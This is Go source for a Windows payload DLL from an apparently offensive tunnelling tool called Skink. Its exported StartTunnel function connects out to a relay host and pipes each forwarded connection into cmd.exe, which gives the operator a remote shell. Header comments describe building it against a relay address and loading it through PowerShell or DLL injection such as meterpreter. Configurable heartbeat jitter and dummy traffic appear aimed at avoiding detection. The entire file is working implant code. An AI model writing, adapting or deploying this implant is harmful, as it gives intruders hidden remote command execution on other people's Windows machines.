//go:build cgo

// Payload DLL: Windows DLL that connects back through Skink relay.
//
// Build via skink payload (handles cross-compilation):
//
//	skink payload dll --relay relay.example.com:9090 --pass <relay-pass>
//
// Load via PowerShell:
//
//	$dll = Add-Type -MemberDefinition @'
//	  [DllImport("payload.dll")] public static extern void StartTunnel();
//	'@ -Name "SkinkPayload" -PassThru
//	[SkinkPayload]::StartTunnel()
//
// Or via DLL injection (meterpreter, etc.).
//
// NOTE: This DLL exports StartTunnel with a standard c-shared signature.
// It does NOT support rundll32.exe calling convention (which requires a
// CALLBACK(HWND, HINSTANCE, LPSTR, int) signature). Use manual loading
// or injection instead.
//
// Config is injected via ldflags at build time.
package main

import "C"

import (
	"fmt"
	"net"
	"os/exec"
	"strconv"
	"time"

	"github.com/octagono/skink/src/tunnel"
	log "github.com/schollz/logger"
)

// Overridden by -ldflags -X at build time via skink payload command.
var (
	relayAddr    = "127.0.0.1:9090"
	relayPass    = ""
	subdomain    = ""
	password     = ""
	transport    = "tcp"
	heartbeatSec = "30"
	jitterStr    = "0.4"
	dummyTraffic = ""
)

//export StartTunnel
func StartTunnel() {
	log.SetLevel("error")

	hbInterval, _ := strconv.Atoi(heartbeatSec)
	if hbInterval <= 0 {
		hbInterval = 30
	}
	jitter, _ := strconv.ParseFloat(jitterStr, 64)
	if jitter < 0 || jitter > 1 {
		jitter = 0.4
	}

	// Start local shell listener on random port
	listener, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		return
	}
	port := listener.Addr().(*net.TCPAddr).Port
	defer listener.Close()

	cfg := tunnel.Config{
		ServerAddr: relayAddr,
		ServerPass: relayPass,
		Subdomain:  subdomain,
		Password:   password,
		TunnelType: tunnel.TunnelTypeTCP,
		LocalAddr:  fmt.Sprintf("127.0.0.1:%d", port),
		Transport:  transport,
		Heartbeat: tunnel.HeartbeatConfig{
			Interval: time.Duration(hbInterval) * time.Second,
			Jitter:   jitter,
		},
	}
	if dummyTraffic != "" {
		if dur, err := time.ParseDuration(dummyTraffic); err == nil {
			cfg.DummyTrafficInterval = dur
		}
	}

	client := tunnel.NewClient(cfg)
	go func() {
		_ = client.Start()
	}()

	// Accept tunnel-forwarded connections and spawn cmd.exe for each
	for {
		conn, err := listener.Accept()
		if err != nil {
			continue
		}
		go handleShell(conn)
	}
}

func handleShell(conn net.Conn) {
	defer conn.Close()
	cmd := exec.Command("cmd.exe")
	cmd.Stdin = conn
	cmd.Stdout = conn
	cmd.Stderr = conn
	_ = cmd.Run()
}

func main() {
	StartTunnel()
}
